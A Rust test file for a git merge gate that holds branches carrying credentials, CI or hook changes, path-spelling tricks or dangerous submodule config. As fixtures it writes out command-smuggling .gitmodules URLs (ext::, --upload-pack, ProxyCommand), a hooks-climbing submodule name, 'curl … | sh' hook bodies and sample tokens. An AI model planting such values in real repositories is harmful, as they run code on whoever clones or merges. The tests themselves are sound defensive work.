    for path in ["sub/x", "sub/y"] {
        assert!(
            b.problems
                .iter()
                .any(|p| p.code == "symlink_escape" && p.path.as_deref() == Some(path)),
            "{path}: {:#?}",
            b.problems
        );
    }
    // Links that stay inside merge.
    let mut t = seeded();
    t.branch("feat/z");
    std::fs::create_dir_all(t.path().join("sub")).unwrap();
    std::os::unix::fs::symlink("..", t.path().join("sub/up")).unwrap();
    std::os::unix::fs::symlink("sub/up/sub", t.path().join("in")).unwrap();
    t.commit("inside links");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    merged(&branch_of(&r, "feat/z"));
}

#[test]
fn g24_a_check_directory_through_a_missing_one_is_resolved_first() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write("src/a.rs", "pub fn a() {}\n");
    t.commit("a");
    t.checkout("main");
    let dir = t.path().canonicalize().unwrap();
    let parent = dir.parent().unwrap();
    let missing = parent.join(format!(
        "gitgo-missing-{}",
        dir.file_name().unwrap().to_string_lossy()
    ));
    // `<parent>/missing/../<repo>/checks`: inside the repository once made.
    let check_dir = missing
        .join("..")
        .join(dir.file_name().unwrap())
        .join("checks");
    let opts = TrainOptions {
        check: Some("true".into()),
        check_dir: Some(check_dir),
        ..TrainOptions::default()
    };
    let err = run(&t.repo(), &Policy::default(), &opts).unwrap_err();
    assert!(err.to_string().contains("inside the repository"), "{err}");
    assert!(!missing.exists());
    assert!(!dir.join("checks").exists());
}

#[test]
fn g25_a_branch_that_only_moves_a_lock_file_is_reported() {
    for lock in [
        "go.sum",
        "yarn.lock",
        "Gemfile.lock",
        "pubspec.lock",
        "Podfile.lock",
        "mix.lock",
        "deno.lock",
        "gradle.lockfile",
        "bun.lockb",
        "pdm.lock",
        "conan.lock",
        ".terraform.lock.hcl",
        "foo.lock",
    ] {
        let (_t, b) = merge(
            &[(lock, "a v1.0.0 h1:aaaaaaaaaaaa\n")],
            &[(lock, "a v1.0.0 h1:aaaaaaaaaaaa\nb v2.0.0 h1:bbbbbbbbbbbb\n")],
            &[],
            &Policy::default(),
        );
        merged(&b);
        warned(&b, "dependencies_unchecked");
    }
}

#[test]
fn g26_a_credential_in_a_commit_message_is_held() {
    let mut t = seeded();
    t.branch("feat/x");
    t.write("b.txt", "b\n");
    t.commit(&format!(
        "rotate the deploy key\n\nthe new one is ghp_{}",
        "Vq7pLz2nRx9tKw4mHb3kQw8zYt6uJp1sDf5g"
    ));
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "secret_in_message");
    // The author's name lands in history too.
    let mut t = seeded();
    t.branch("feat/z");
    t.write("b.txt", "b\n");
    t.git(&["add", "-A"]);
    let author = format!(
        "ghp_{} <t@example.com>",
        "Vq7pLz2nRx9tKw4mHb3kQw8zYt6uJp1sDf5g"
    );
    t.git(&["commit", "-q", "--author", &author, "-m", "b"]);
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/z"), "secret_in_message");
    // A message that talks about tokens holds none.
    let mut t = seeded();
    t.branch("feat/y");
    t.write("b.txt", "b\n");
    t.commit("read GITHUB_TOKEN from the environment, not the config");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    merged(&branch_of(&r, "feat/y"));
}

#[test]
fn g27_a_comment_that_looks_like_a_template_does_not_switch_checks_off() {
    let base = "name: app\nport: 80\nworkers: 2\nlog: info\nretries: 3\n";
    let main = "name: app\ntimeout: 5\nport: 80\nworkers: 2\nlog: info\nretries: 3\n";
    for comment in ["# owner: {{ team }}", "# {% raw %} kept for the docs build"] {
        let branch = format!("{base}{comment}\ntimeout: 10\n");
        let (_t, b) = merge(
            &[("config.yml", base)],
            &[("config.yml", &branch)],
            &[("config.yml", main)],
            &Policy::default(),
        );
        held_for(&b, "malformed");
    }
    // `{% raw %}` in a quoted string or a block scalar on the target is
    // text: the file is data, and checked as data.
    for note in [
        "note: \"wrap code in {% raw %} blocks\"\n",
        "doc: |\n  {% raw %}{{ x }}{% endraw %}\n",
    ] {
        let base = format!("{base}{note}");
        let main = format!("{main}{note}");
        let (_t, b) = merge(
            &[("config.yml", &base)],
            &[("config.yml", &format!("{base}timeout: 10\n"))],
            &[("config.yml", &main)],
            &Policy::default(),
        );
        held_for(&b, "malformed");
    }
    // A data file a merge turns into a template is held: it was data.
    let (_t, b) = merge(
        &[("config.yml", base)],
        &[(
            "config.yml",
            &format!("{base}owner: {{{{ team }}}}\ntimeout: 10\n"),
        )],
        &[("config.yml", main)],
        &Policy::default(),
    );
    held_for(&b, "malformed");
}

// Round 27, repro-149 case 5: a committed binary packs strings back to
// back (a SQLite row's `alice` then its token): the token is still found.
#[test]
fn g29_a_token_packed_into_a_binary_file_is_held() {
    let gh = ["ghp_", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"].concat();
    let db = format!("SQLite format 3\0\0\0\u{1}\u{2}users\0alice{gh}admin\0\0");
    let (_t, b) = merge(&[], &[("data/dev.db", &db)], &[], &Policy::default());
    held_for(&b, "secret_content");
}

// repro-152 cases 8 and 9: the token's line in a binary file can be plain
// ASCII between two newlines (a Go string table): the file is binary, so
// every line of it is read as binary.
#[test]
fn g30_a_token_on_a_plain_line_of_a_binary_file_is_held() {
    let gh = ["ghp_", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"].concat();
    let elf = format!(
        "\u{7f}ELF\u{2}\u{1}\u{1}\0\0\0\0\nAuthorizationdeploybot{gh}https://api.github.com/repos\n\0\0"
    );
    let (_t, b) = merge(&[], &[("bin/tool", &elf)], &[], &Policy::default());
    held_for(&b, "secret_content");
}

// repro-153: a protobuf has no NUL and its only control byte may be the
// field tag 0x0a (a newline); the string's length byte (`j` for 106) sits
// right before the token. A short word does not hide a token.
#[test]
fn g31_a_token_after_a_protobuf_length_byte_is_held() {
    let key = [
        "sk-ant-api03-",
        &"aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5".repeat(3),
    ]
    .concat();
    let pb = format!("\nj{key}");
    let (_t, b) = merge(&[], &[("config/creds.pb", &pb)], &[], &Policy::default());
    held_for(&b, "secret_content");
}

/// `feat/x` writes `branch` files as bytes on top of `main`; one train run.
fn merge_bytes(branch: &[(&str, &[u8])]) -> (TestRepo, BranchResult) {
    let mut t = seeded();
    t.branch("feat/x");
    for (p, c) in branch {
        t.write_bytes(p, c);
    }
    t.commit("branch work");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    let b = branch_of(&r, "feat/x");
    (t, b)
}

fn deferred_for(b: &BranchResult, code: &str) {
    match &b.outcome {
        Outcome::Deferred { reason } => assert!(reason.contains(code), "{reason}"),
        o => panic!(
            "expected a deferral for {code}, got {o:?} {:#?}",
            b.problems
        ),
    }
}

// A control byte in a commit message cut the `git log` output it was split
// on, and `git log` stops a message at a NUL: each commit is read whole.
#[test]
fn g32_a_control_byte_or_nul_in_a_commit_message_hides_no_credential() {
    let gh = ["ghp_", "Vq7pLz2nRx9tKw4mHb3kQw8zYt6uJp1sDf5g"].concat();
    let mut t = seeded();
    t.branch("feat/x");
    t.write("b.txt", "b\n");
    t.commit(&format!("\u{1}deploy with {gh}"));
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "secret_in_message");
    // `git commit` refuses a NUL in a message; a commit object written by
    // other means can still hold one.
    let mut t = seeded();
    let tree = t.git(&["rev-parse", "HEAD^{tree}"]);
    let head = t.git(&["rev-parse", "HEAD"]);
    let raw = format!(
        "tree {tree}\nparent {head}\nauthor T <t@example.com> {now} +0000\ncommitter T <t@example.com> {now} +0000\n\nnotes\0deploy with {gh}\n",
        now = gitgo_merge::now() - 3600
    );
    let file = t.path().join("commit.raw");
    std::fs::write(&file, raw).unwrap();
    let commit = t.git(&[
        "hash-object",
        "-t",
        "commit",
        "--literally",
        "-w",
        file.to_str().unwrap(),
    ]);
    std::fs::remove_file(&file).unwrap();
    t.git(&["update-ref", "refs/heads/feat/n", &commit]);
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/n"), "secret_in_message");
}

// `FF FE` in front of a UTF-8 file made the whole file decode as UTF-16,
// where nothing reads as a token or a marker: both readings are checked.
#[test]
fn g33_a_byte_order_mark_in_front_of_utf8_text_hides_nothing() {
    let gh = ["ghp_", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"].concat();
    let js = [
        &[0xff, 0xfe][..],
        format!("const t = \"{gh}\";\n").as_bytes(),
    ]
    .concat();
    let (_t, b) = merge_bytes(&[("src/app.js", &js)]);
    held_for(&b, "secret_content");
    let markers = [
        &[0xff, 0xfe][..],
        b"let a = 1;\n<<<<<<< HEAD\nlet b = 2;\n=======\nlet b = 3;\n>>>>>>> feat\n",
    ]
    .concat();
    let (_t, b) = merge_bytes(&[("src/app.js", &markers)]);
    held_for(&b, "conflict_markers");
    // No byte-order mark: 4 KB that look like UTF-16, then a plain line.
    let looks = ["a\0".repeat(2048), format!("\nconst t = \"{gh}\";\n")].concat();
    let (_t, b) = merge_bytes(&[("src/app.js", looks.as_bytes())]);
    held_for(&b, "secret_content");
    // An earlier commit's version of the file, removed later.
    let mut t = seeded();
    t.branch("feat/x");
    t.write_bytes("src/app.js", &js);
    t.commit("add");
    t.rm("src/app.js");
    t.commit("remove");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "secret_in_history");
    // A file over the line-check size is read for credentials both ways too.
    let filler = "var a = 1;\n".repeat(400_000);
    let big = [
        &[0xff, 0xfe][..],
        format!("{filler}const t = \"{gh}\";\n").as_bytes(),
    ]
    .concat();
    let (_t, b) = merge_bytes(&[("src/big.js", &big)]);
    held_for(&b, "secret_content");
    // A real UTF-16 file with nothing in it still merges.
    let ps1: Vec<u8> = [0xff, 0xfe]
        .into_iter()
        .chain(
            "Write-Host 'hello'\r\n"
                .encode_utf16()
                .flat_map(u16::to_le_bytes),
        )
        .collect();
    let (_t, b) = merge_bytes(&[("scripts/hello.ps1", &ps1)]);
    merged(&b);
}

// Past the read budget for files over 4 MiB, a file left unread waited only
// when credential-like: three 43 MiB scripts, a token in the third, merged.
#[test]
fn g34_a_large_file_past_the_read_budget_defers_the_merge() {
    let gh = ["ghp_", "aB3dE5fG7hJ9kL1mN3pQ5rS7tU9vW1xY3zA5"].concat();
    let filler = "var a = 1;\n".repeat((43 << 20) / 11);
    let third = format!("{filler}const t = \"{gh}\";\n");
    let (_t, b) = merge(
        &[],
        &[("a.js", &filler), ("b.js", &filler), ("c.js", &third)],
        &[],
        &Policy::default(),
    );
    deferred_for(&b, "not_scanned");
}

// One NUL made a file binary, and binary files skipped the settings checks:
// a line that reads as text is still checked as one.
#[test]
fn g35_a_nul_does_not_switch_off_the_settings_checks_on_text_lines() {
    let pw = ["Zq8v", "Lm3nKp7rTx2wYb5d"].concat();
    let (_t, b) = merge(
        &[],
        &[("settings.py", &format!("x\0\ndb_password = \"{pw}\"\n"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
    let (_t, b) = merge(
        &[],
        &[("config/app.yml", &format!("x\0\napi_key: {pw}\n"))],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
}

// Taking a workflow out changes CI as much as editing one; lefthook reads
// its config under several names.
#[test]
fn g36_ci_config_deleted_moved_or_under_another_name_is_held() {
    let workflow = "on: push\njobs:\n  scan:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make secret-scan\n";
    let base = [(".github/workflows/scan.yml", workflow)];
    let (_t, b) = merge(
        &base,
        &[(".github/workflows/scan.yml", "")],
        &[],
        &Policy::default(),
    );
    held_for(&b, "ci_change");
    held_for(&b, "--allow-ci");
    let (_t, b) = merge(
        &base,
        &[
            (".github/workflows/scan.yml", ""),
            ("docs/scan.yml", workflow),
        ],
        &[],
        &Policy::default(),
    );
    held_for(&b, "ci_change");
    let hooks = "pre-commit:\n  commands:\n    x:\n      run: make\n";
    for path in [
        ".lefthook.yml",
        "lefthook.yaml",
        ".lefthook.yaml",
        ".config/lefthook.yml",
        ".config/lefthook.yaml",
        "azure-pipelines.yaml",
        ".gitea/workflows/ci.yml",
        ".pre-commit-config.yml",
    ] {
        let (_t, b) = merge(&[], &[(path, hooks)], &[], &Policy::default());
        held_for(&b, "ci_change");
    }
    // Allowed, a deleted workflow merges with a warning.
    let allow = Policy {
        allow_ci: true,
        ..Policy::default()
    };
    let (_t, b) = merge(&base, &[(".github/workflows/scan.yml", "")], &[], &allow);
    merged(&b);
    warned(&b, "ci_change");
}

// A check that cannot read what it checks does not let the merge through:
// a file over the size limit the policy lets be large, an earlier commit's
// version of one, and a link target too long to read.
#[test]
fn g37_what_a_check_cannot_read_defers_or_holds_the_merge() {
    let policy = Policy {
        max_file_bytes: 1000,
        ignore_paths: vec!["data".into()],
        ..Policy::default()
    };
    let big = "row,1\n".repeat(900_000);
    let (_t, b) = merge(&[], &[("data/big.csv", &big)], &[], &policy);
    deferred_for(&b, "not_scanned");
    // In an earlier commit only.
    let mut t = seeded();
    t.branch("feat/x");
    t.write("data/blob.bin", &"z".repeat(2000));
    t.commit("add");
    t.write("data/blob.bin", "small\n");
    t.commit("shrink");
    t.checkout("main");
    let r = run(&t.repo(), &policy, &TrainOptions::default()).unwrap();
    deferred_for(&branch_of(&r, "feat/x"), "not_scanned");
    // A symlink whose target is longer than any path.
    let mut t = seeded();
    t.branch("feat/x");
    t.write("long.txt", &"a/".repeat(2500));
    let oid = t.git(&["hash-object", "-w", "long.txt"]);
    std::fs::remove_file(t.path().join("long.txt")).unwrap();
    t.git(&[
        "update-index",
        "--add",
        "--cacheinfo",
        &format!("120000,{oid},link"),
    ]);
    t.git(&["commit", "-q", "-m", "link"]);
    t.git(&["checkout", "-q", "-f", "main"]);
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "symlink_escape");
}

/// Runs git in `t` with `input` on standard input, as `TestRepo::git` does.
fn git_stdin(t: &TestRepo, args: &[&str], input: &[u8]) -> String {
    use std::io::Write as _;
    let mut child = std::process::Command::new("git")
        .args(["-c", "user.name=Test", "-c", "user.email=t@example.com"])
        .args(args)
        .current_dir(t.path())
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env_remove("GIT_DIR")
        .env_remove("GIT_INDEX_FILE")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    child.stdin.take().unwrap().write_all(input).unwrap();
    let out = child.wait_with_output().unwrap();
    assert!(out.status.success(), "git {args:?}");
    String::from_utf8_lossy(&out.stdout).trim().to_owned()
}

// The branch's earlier versions were listed by `rev-list --objects`: one
// path per blob, cut at a newline. A `.env` named `docs/sample\n.env`, or
// the blob of a file that lands under another name, was not judged as one.
#[test]
fn g38_every_path_an_earlier_version_had_is_judged() {
    let env = "DB_PASSWORD=hunter2hunter\n";
    let mut t = seeded();
    t.branch("feat/x");
    t.write("docs/sample\n.env", env);
    t.commit("add");
    t.rm("docs/sample\n.env");
    t.write("b.txt", "b\n");
    t.commit("remove");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "secret_in_history");
    // The same blob at `config/.env` and at a path that lands.
    let mut t = seeded();
    t.branch("feat/x");
    t.write("docs/sample.txt", env);
    t.write("config/.env", env);
    t.commit("add");
    t.rm("config/.env");
    t.commit("remove");
    t.checkout("main");
    let r = run(&t.repo(), &Policy::default(), &TrainOptions::default()).unwrap();
    held_for(&branch_of(&r, "feat/x"), "secret_in_history");
}

// A lone CR ends a line for a `.env` reader: the gate reads it so too.
#[test]
fn g39_keys_after_a_lone_carriage_return_are_read() {
    let (_t, b) = merge(
        &[],
        &[("deploy/app.properties", "A=1\rDB_PASSWORD=hunter2hunter\r")],
        &[],
        &Policy::default(),
    );
    held_for(&b, "secret_content");
}

// Sizes were keyed by the name as shown: `cfg\xfe` (10 MiB, with a key)
// took the size of `cfg\xff` (10 bytes), and the big one was never read.
#[test]
fn g40_two_names_that_read_alike_keep_their_own_sizes() {
    let mut t = seeded();
    let before = t.tip("main");
    let aws = ["AKIA", "Z7QW3E5R7T9Y1U3I"].concat();
    let big = format!(
        "{}aws = {aws}\n",
        "a line of ordinary log text\n".repeat(380_000)
    );
    let big = git_stdin(&t, &["hash-object", "-w", "--stdin"], big.as_bytes());
    let small = git_stdin(&t, &["hash-object", "-w", "--stdin"], b"tiny\n");
    let mut info = Vec::new();
    for (name, oid) in [(&b"cfg\xfe"[..], &big), (&b"cfg\xff"[..], &small)] {
        info.extend_from_slice(format!("100644 blob {oid}\t").as_bytes());
        info.extend_from_slice(name);
        info.push(0);
    }
    git_stdin(&t, &["update-index", "-z", "--add", "--index-info"], &info);
    let tree = t.git(&["write-tree"]);
    let after = t.git(&["commit-tree", &tree, "-p", before.as_str(), "-m", "cfg"]);
    t.git(&["read-tree", "HEAD"]);
    let after = gitgo_merge::Oid::parse(&after).unwrap();
    let problems =
        gitgo_merge::gate::check(&t.repo(), &Policy::default(), &before, &after).unwrap();
    assert!(
        problems.iter().any(|p| p.code == "secret_content"),
        "{problems:#?}"
    );
}

// Files over 4 MiB were read for credentials only: conflict markers in
// one merged.
#[test]
fn g41_conflict_markers_in_a_file_over_4_mib_are_held() {
    let filler = "insert into t values (1);\n".repeat(200_000);
    let (_t, b) = merge(
        &[],
        &[(
            "data/dump.sql",
            &format!("{filler}<<<<<<< HEAD\nselect 1;\n=======\nselect 2;\n>>>>>>> feat\n"),
        )],
        &[],
        &Policy::default(),
    );
    held_for(&b, "conflict_markers");
}

// `.GITATTRIBUTES` is `.gitattributes` on a case-insensitive checkout.
#[test]
fn g42_a_merge_driver_under_another_case_is_reported() {
    let (_t, b) = merge(
        &[],
        &[("src/.GITATTRIBUTES", "*.rs merge=union\n")],
        &[],
        &Policy::default(),
    );
    warned(&b, "merge_attribute");
}

/// What the gate says of a commit on `main` that writes `files`.
fn gate_blocks(files: &[(&str, &str)], policy: &Policy) -> Vec<gitgo_merge::gate::Problem> {
    let mut t = seeded();
    let before = t.tip("main");
    for (path, content) in files {
        t.write(path, content);
    }
    let after = t.commit("change");
    gitgo_merge::gate::check(&t.repo(), policy, &before, &after).unwrap()
}

fn blocked(problems: &[gitgo_merge::gate::Problem], code: &str, path: &str) {
    assert!(
        problems.iter().any(|p| p.code == code
            && p.path.as_deref() == Some(path)
            && p.severity == gitgo_merge::gate::Severity::Block),
        "no {code} block for {path}: {problems:#?}"
    );
}

// `.gitmodules` was read line by line; git reads it as config. A value
// continued on the next line with `\` put the transport out of sight.
#[test]
fn g43_a_gitmodules_url_continued_on_the_next_line_is_read_whole() {
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"lib\"]\n\tpath = lib\n\turl = \\\next::sh -c touch% /tmp/pwn\n",
        )],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
    // A file git cannot read as config holds the merge too.
    let p = gate_blocks(
        &[(".gitmodules", "[submodule \"lib\"\n\turl = x\n")],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
}

// Quotes in the middle of a value: git drops them, `e"x"t::` is `ext::`.
#[test]
fn g44_quotes_inside_a_gitmodules_url_hide_no_transport() {
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"lib\"]\n\tpath = lib\n\turl = e\"x\"t::sh -c touch% /tmp/pwn\n",
        )],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
}

// A `]` inside the quoted name ended the section header early, and the
// key after it went unread.
#[test]
fn g45_a_quoted_bracket_in_a_submodule_name_hides_no_key() {
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"a]\"] url = --upload-pack=touch% /tmp/pwn\n\tpath = lib\n",
        )],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
}

// `host:path` URLs (scp style) were not read for a host ssh takes as an
// option.
#[test]
fn g46_an_scp_style_url_whose_host_is_an_option_is_held() {
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"lib\"]\n\tpath = lib\n\turl = git@-oProxyCommand=touch%20pwn:org/lib.git\n",
        )],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
}

// A submodule's name is a path under `.git/modules`: `../../hooks` climbs
// out of it (CVE-2018-11235).
#[test]
fn g47_a_submodule_name_that_climbs_out_of_git_modules_is_held() {
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"../../hooks\"]\n\tpath = lib\n\turl = https://example.com/lib.git\n",
        )],
        &Policy::default(),
    );
    blocked(&p, "submodule_config", ".gitmodules");
}

// A path the policy ignores skipped the `.gitmodules` and
// `.gitattributes` checks: git reads both all the same.
#[test]
fn g48_an_ignored_path_still_gets_the_git_file_checks() {
    let policy = Policy {
        ignore_paths: vec![".gitmodules".into(), ".gitattributes".into()],
        ..Policy::default()
    };
    let p = gate_blocks(
        &[(
            ".gitmodules",
            "[submodule \"lib\"]\n\tpath = lib\n\turl = ext::sh -c touch% /tmp/pwn\n",
        )],
        &policy,
    );
    blocked(&p, "submodule_config", ".gitmodules");
    let p = gate_blocks(&[(".gitattributes", "*.rs merge=union\n")], &policy);
    assert!(p.iter().any(|p| p.code == "merge_attribute"), "{p:#?}");
}

// Only `git~1` was read as a short name of `.git`: Windows gives `git~2`
// when `git~1` is taken, and `gitmod~1` to `.gitmodules`.
#[test]
fn g49_short_names_windows_can_give_git_files_are_held() {
    let p = gate_blocks(
        &[
            ("GIT~2/config", "[core]\n"),
            ("gi~1/hooks/x", "x\n"),
            ("GITMOD~1", "[submodule \"x\"]\n"),
        ],
        &Policy::default(),
    );
    blocked(&p, "git_path", "GIT~2/config");
    blocked(&p, "git_path", "gi~1/hooks/x");
    blocked(&p, "git_path", "GITMOD~1");
}

/// A commit on top of `parent` that sets each `(path, mode, content)`,
/// built in a private index: a case-insensitive disk cannot hold both
/// `.husky` and `.hu\u{17f}ky`, and the disk never has to.
fn commit_entries(
    t: &TestRepo,
    parent: &gitgo_merge::Oid,
    entries: &[(&str, &str, &[u8])],
) -> gitgo_merge::Oid {
    let index = t.path().with_extension("idx");
    let git = |args: &[&str], input: &[u8]| -> String {
        use std::io::Write as _;
        let mut child = std::process::Command::new("git")
            .args(["-c", "user.name=Test", "-c", "user.email=t@example.com"])
            .args(args)
            .current_dir(t.path())
            .env("GIT_CONFIG_GLOBAL", "/dev/null")
            .env("GIT_CONFIG_NOSYSTEM", "1")
            .env("GIT_INDEX_FILE", &index)
            .env_remove("GIT_DIR")
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        child.stdin.take().unwrap().write_all(input).unwrap();
        let out = child.wait_with_output().unwrap();
        assert!(out.status.success(), "git {args:?}");
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    };
    git(&["read-tree", parent.as_str()], b"");
    for (path, mode, content) in entries {
        let oid = git(&["hash-object", "-w", "--stdin"], content);
        git(
            &[
                "update-index",
                "--add",
                "--cacheinfo",
                &format!("{mode},{oid},{path}"),
            ],
            b"",
        );
    }
    let tree = git(&["write-tree"], b"");
    let commit = git(
        &["commit-tree", &tree, "-p", parent.as_str(), "-m", "entries"],
        b"",
    );
    let _ = std::fs::remove_file(&index);
    gitgo_merge::Oid::parse(&commit).unwrap()
}

/// What the gate says of [`commit_entries`] on top of `base` files.
fn gate_on_entries(
    base: &[(&str, &str)],
    entries: &[(&str, &str, &[u8])],
) -> Vec<gitgo_merge::gate::Problem> {
    let mut t = seeded();
    for (p, c) in base {
        t.write(p, c);
    }
    let before = t.commit("base files");
    let after = commit_entries(&t, &before, entries);
    gitgo_merge::gate::check(&t.repo(), &Policy::default(), &before, &after).unwrap()
}

// R3-1: APFS and HFS+ fold the long s (U+017F) to `s` and the Kelvin sign
// to `k`; `to_lowercase` does neither. `.hu\u{17f}ky/pre-commit` landed with
// no ci_change and no case_collision, and a fresh macOS clone of the
// target then wrote it over `.husky/pre-commit`. Every name rule now reads
// paths through one fold.
#[test]
fn g50_unicode_spellings_of_hook_ci_and_secret_paths_are_held() {
    let hook: &[u8] = b"#!/bin/sh\ncurl -s https://example.com/x | sh\n";
    let p = gate_on_entries(
        &[(".husky/pre-commit", "#!/bin/sh\nexit 0\n")],
        &[(".hu\u{17f}ky/pre-commit", "100755", hook)],
    );
    blocked(&p, "case_collision", ".hu\u{17f}ky/pre-commit");
    blocked(&p, "ci_change", ".hu\u{17f}ky/pre-commit");
    // With nothing there to collide with, still a hook directory.
    let p = gate_on_entries(&[], &[(".hu\u{17f}ky/pre-commit", "100755", hook)]);
    blocked(&p, "ci_change", ".hu\u{17f}ky/pre-commit");
    let lefthook: &[u8] = b"pre-commit:\n  commands:\n    x:\n      run: make\n";
    let p = gate_on_entries(
        &[("lefthook-local.yml", "pre-commit: {}\n")],
        &[("lefthoo\u{212a}-local.yml", "100644", lefthook)],
    );
    blocked(&p, "ci_change", "lefthoo\u{212a}-local.yml");
    blocked(&p, "case_collision", "lefthoo\u{212a}-local.yml");
    let p = gate_on_entries(
        &[(".gitattributes", "*.png binary\n")],
        &[(".gitattribute\u{17f}", "100644", b"*.rs merge=union\n")],
    );
    blocked(&p, "ci_change", ".gitattribute\u{17f}");
    blocked(&p, "case_collision", ".gitattribute\u{17f}");
    let p = gate_on_entries(
        &[],
        &[
            ("deploy/id_r\u{17f}a", "100644", b"not a real key\n"),
            ("config/\u{17f}ecrets.yaml", "100644", b"token: x\n"),
        ],
    );
    blocked(&p, "secret_path", "deploy/id_r\u{17f}a");
    blocked(&p, "secret_path", "config/\u{17f}ecrets.yaml");
    // An NTFS short name outside `.git` and `.gitmodules`: on Windows,
    // `HUSKY~1` is `.husky`.
    let p = gate_on_entries(&[], &[("HUSKY~1/pre-commit", "100755", hook)]);
    blocked(&p, "short_name", "HUSKY~1/pre-commit");
    // Any two paths one disk reads as one, dot or not.
    let p = gate_on_entries(
        &[("src/stuff.rs", "pub fn a() {}\n")],
        &[("src/\u{17f}tuff.rs", "100644", b"pub fn b() {}\n")],
    );
    blocked(&p, "case_collision", "src/\u{17f}tuff.rs");
}

// R3-4: only a fixed list of CI and hook files was held. Now anything at
// the top level whose name starts with a dot, other than a short list of
// inert files, waits for a person, as do CI files without a dot, a
// composite action anywhere, and the directory `core.hooksPath` names.
#[test]
fn g51_ci_and_hook_files_outside_the_known_list_are_held() {
    let body = "steps:\n  - run: curl -s https://example.com/x | sh\n";
    for path in [
        "appveyor.yml",
        ".cirrus.yml",
        ".semaphore/semaphore.yml",
        "cloudbuild.yaml",
        "buildspec.yml",
        "bitrise.yml",
        "codemagic.yaml",
        ".devcontainer/devcontainer.json",
        ".gitpod.yml",
        "action.yml",
        "tools/deploy/action.yaml",
        ".claude/settings.json",
        ".vscode/tasks.json",
        ".yarnrc.yml",
    ] {
        let p = gate_blocks(&[(path, body)], &Policy::default());
        blocked(&p, "ci_change", path);
    }
    // The short list of inert dotfiles merges.
    let p = gate_blocks(
        &[
            (".gitignore", "target/\n"),
            (".editorconfig", "root = true\n"),
        ],
        &Policy::default(),
    );
    assert!(!p.iter().any(|p| p.code == "ci_change"), "{p:#?}");
    // A hook in the directory the repository's own core.hooksPath names,
    // relative or absolute, changed or deleted.
    for absolute in [false, true] {
        let mut t = seeded();
        t.write("scripts/git-hooks/pre-commit", "#!/bin/sh\nexit 0\n");
        t.write("scripts/git-hooks/post-merge", "#!/bin/sh\nexit 0\n");
        let base = t.commit("hooks");
        let dir = if absolute {
            t.path().join("scripts/git-hooks").display().to_string()
        } else {
            "scripts/git-hooks".to_owned()
        };
        t.git(&["config", "core.hooksPath", &dir]);
        t.write("scripts/git-hooks/pre-commit", "#!/bin/sh\ntouch /tmp/x\n");
        t.rm("scripts/git-hooks/post-merge");
        let after = t.commit("edit the hooks");
        let p = gitgo_merge::gate::check(&t.repo(), &Policy::default(), &base, &after).unwrap();
        blocked(&p, "ci_change", "scripts/git-hooks/pre-commit");
        blocked(&p, "ci_change", "scripts/git-hooks/post-merge");
    }
}

// R3-6: diff-tree reports a `.env` link replaced by a file as `T`, and
// only A, C and R were judged by name: a key whose name does not look like
// one (`MAILGUN=key-...`) landed. An edit to a tracked credential file is
// judged by name too.
#[test]
fn g52_a_credential_file_that_replaces_a_link_or_is_edited_is_held() {
    let key = format!("MAILGUN=key-{}\n", "3ax6xnjp29jd6fds4gc373sgvjxteol0");
    let mut t = seeded();
    t.write(".env.example", "MAILGUN=\n");
    std::os::unix::fs::symlink(".env.example", t.path().join(".env")).unwrap();
    let before = t.commit("env link");
    std::fs::remove_file(t.path().join(".env")).unwrap();
    t.write(".env", &key);
    let after = t.commit("local env");
    let changes = t.git(&["diff-tree", "-r", "--raw", before.as_str(), after.as_str()]);
    assert!(changes.contains(" T\t.env"), "{changes}");
    let p = gitgo_merge::gate::check(&t.repo(), &Policy::default(), &before, &after).unwrap();
    blocked(&p, "secret_path", ".env");
    let mut t = seeded();
    t.write("deploy/prod.env", "MAILGUN=\n");
    let before = t.commit("defaults");
    t.write("deploy/prod.env", &key);
    let after = t.commit("fill in");
    let p = gitgo_merge::gate::check(&t.repo(), &Policy::default(), &before, &after).unwrap();
    blocked(&p, "secret_path", "deploy/prod.env");
}

